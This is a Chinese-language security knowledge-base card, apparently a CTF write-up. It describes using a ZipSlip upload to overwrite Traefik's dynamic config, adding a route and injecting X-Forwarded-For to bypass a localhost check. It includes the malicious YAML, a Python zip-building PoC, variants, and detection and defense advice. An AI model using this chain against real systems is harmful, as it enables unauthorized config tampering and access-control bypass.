---
id: web-generic-file-upload-zipslip-traefik-dynamic-config-xff-route
title: ZipSlip 覆盖 Traefik file provider 动态配置：新增路由并用 customRequestHeaders 注入 X-Forwarded-For 绕过 localhost 校验
type: scenario
domain: web
path: web/generic/file-upload
technique: zipslip-overwrite-traefik-dynamic-config-xff-bypass
tags:
- zipslip
- path-traversal
- file-upload
- traefik
- file-provider
- config-overwrite
- x-forwarded-for
- reverse-proxy
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1084
  verified_at: '2026-12-12T17:59:03+08:00'
  notes: 已对照原文与11张图片核对：traefik.yml file provider路径、原dynamic.yml两路由、Go后端flag的X-Forwarded-For contains校验、ZipSlip覆盖dynamic.yml并新增flag路由与customRequestHeaders注入均与原文一致；traefik v3.2.3为挑战环境非受影响版本，affected_versions留空正确；解压函数体原文省略，卡以条件式表述ZipSlip前提并已把解压目录标注为按PoC推断；标题正文无比赛名
url: /docs/web/generic/file-upload/web-generic-file-upload-zipslip-traefik-dynamic-config-xff-route/
draft: false
kb_aliases:
- ZipSlip 覆盖动态配置
- Traefik file provider 劫持
- customRequestHeaders X-Forwarded-For
- 上传解压改写路由
- XFF localhost 校验绕过
---

# 一句话结论

上传功能把 zip 解压到 `./uploads` 且不校验 entry 路径时，构造 entry 名 `../../../app/.config/dynamic.yml` 即可用 ZipSlip 覆盖 Traefik file provider 监听的动态配置文件；Traefik 热加载后新增指向后端的 `/flag` 路由，并通过 `middlewares.headers.customRequestHeaders` 把 `X-Forwarded-For` 强制写成 `127.0.0.1`，使后端 `strings.Contains(X-Forwarded-For, "127.0.0.1")` 的 localhost 限制失效，从而访问原本不可达的 `/flag`。

# 原理

- **ZipSlip**：Go 侧 `zip.File.Name` 可以是 `../../../app/.config/dynamic.yml`；若解压逻辑直接按 `filepath.Join(destDir, file.Name)` 拼接并创建文件，路径会逃出 `uploads` 目录。本文目标的解压目录按原 PoC 的穿越路径推断为 `/app/uploads`，`../../../app/.config/dynamic.yml` 落到 `/app/.config/dynamic.yml`（即 Traefik 的 file provider 配置），实现任意配置覆盖。
- **Traefik file provider 热加载**：`traefik.yml` 中 `providers.file.filename: /app/.config/dynamic.yml`，Traefik 监听该文件，文件变化后重新加载 routers/services/middlewares，无需重启。原 `dynamic.yml` 只注册了 `/public/index` 与 `/public/upload` 两条路由（转发到 `http://127.0.0.1:8080`），因此后端的 `/flag` 经 Traefik 不可达。
- **覆盖配置新增路由**：写入的 `dynamic.yml` 增加 `routers.flag`（`rule: Path(/flag)`，`service: proxy`），并给路由挂载 middleware `forwardedHeaders`；该 middleware 的 `headers.customRequestHeaders.X-Forwarded-For: "{127.0.0.1}"` 会在 Traefik 转发时覆盖请求头。
- **后端校验被绕过**：后端 `/flag` 逻辑是 `xForwardedFor := c.GetHeader("X-Forwarded-For"); if !strings.Contains(xForwardedFor, "127.0.0.1") { 400 }`。Traefik 注入的 XFF 使其通过；攻击者无需真正来自 127.0.0.1。
- **成立条件**：应用与 Traefik 共享可写文件系统（同容器/同卷），配置目录对应用进程可写，且 ZIP 解压没有做 `..` 清洗或前缀校验；Traefik 的 file provider 未限制监听范围。

# 触发条件

- 存在接受 zip 并服务端解压的上传功能，解压实现存在 ZipSlip（entry 名未规范化、未校验解压后路径前缀）。
- 应用知道或可猜出 Traefik 动态配置路径，且应用进程对该路径有写权限（同容器、同挂载卷或目录权限过宽）。
- Traefik 使用 file provider 并监听该文件（默认会热加载）。
- 受保护接口依赖 `X-Forwarded-For` 等内容做 localhost 判断，且信任代理注入的头。

# 利用步骤

1. 收集 `traefik.yml`/`dynamic.yml` 与实际路径（源码、配置泄漏或容器内路径推断），确认 file provider 监听的文件与可写性；本目标是 `/app/.config/dynamic.yml`。
2. 准备新的 `dynamic.yml`：保留原有 proxy service 与 index/upload 路由（避免破坏功能），新增 `/flag` 路由并挂载设置 `X-Forwarded-For: "{127.0.0.1}"` 的 headers middleware。
3. 用 Python `zipfile` 构造恶意 zip：`ZipInfo` 的 filename 设为 `../../../app/.config/dynamic.yml`，内容为新配置；该 entry 在解压时覆盖目标文件。
4. 通过上传接口提交 zip；服务端解压后 Traefik 自动重载。
5. 访问 `http://target/flag`，Traefik 按新路由转发并注入 XFF，后端返回 flag。

# PoC

被覆盖的 `dynamic.yml` 示例（原文）：

```yaml
http:
  middlewares:
    forwardedHeaders:
      headers:
        customRequestHeaders:
          X-Forwarded-For: "{127.0.0.1}"

  services:
    proxy:
      loadBalancer:
        servers:
          - url: "http://127.0.0.1:8080"

  routers:
    index:
      rule: Path(`/public/index`)
      entrypoints: [web]
      service: proxy
      middlewares:
        - forwardedHeaders

    upload:
      rule: Path(`/public/upload`)
      entrypoints: [web]
      service: proxy
      middlewares:
        - forwardedHeaders

    flag:
      rule: Path(`/flag`)
      entrypoints: [web]
      service: proxy
      middlewares:
        - forwardedHeaders
```

构造 ZipSlip 包（原文，路径按目标调整）：

```python
import zipfile

zipFile = zipfile.ZipFile("poc.zip", "a", zipfile.ZIP_DEFLATED)
info = zipfile.ZipInfo("poc.zip")
zipFile.write(r"./dynamic.yml", "../../../app/.config/dynamic.yml", zipfile.ZIP_DEFLATED)
zipFile.close()
```

说明：原文复现环境为 Docker 中运行 Traefik v3.2.3 + Go 后端，成功访问 `/flag`；未在自建环境复跑。

# 变体与关联

- 解压型入口可替换：`tar`/`7z`/`unzip` 命令、zip 软链接 entry、`filepath.Join` 之外的字符串拼接；ZipSlip 的其他通用手法见 [[web-generic-file-upload-ant-zipslip-leading-dotdot-prefix-bypass]]、[[web-generic-file-upload-archive-symlink-extract-read-write]]。
- 配置可换：Nginx/Apache/Caddy/Envoy 的站点配置、`docker-compose.yml`、应用自身的路由/鉴权配置；本质是“可写配置目录 + 热加载”。
- XFF 信任绕过可独立使用：只要是前置代理可注入头、后端只检查头内容（contains/startswith/正则）就可能被绕过；也可用 `X-Forwarded-Host`、`X-Real-IP`、`Forwarded` 等。
- 边界：解压做了 `filepath.Clean` + 前缀校验（`strings.HasPrefix(abs, destDir+string(os.PathSeparator))`）、配置目录对应用只读、Traefik 未启用 file provider 或使用只读挂载时链失败。

# 检测与防御

- 检测：上传 zip 的 entry 名包含 `../`、绝对路径或软链接；解压后动态配置文件 mtime 变化；Traefik 日志出现新增 router/middleware 的加载；后端收到带 `X-Forwarded-For: 127.0.0.1` 却来自非本机的请求。
- 防御：解压前校验每个 entry 规范化后的绝对路径必须位于目标目录内，拒绝绝对路径/`..`/软链接；配置目录与应用目录隔离、只读挂载；file provider 只监听受控路径并限制写权限；后端不要仅凭 `X-Forwarded-For` 判定 localhost，应在边缘清洗客户端传入的 XFF 并只信任受控代理链。
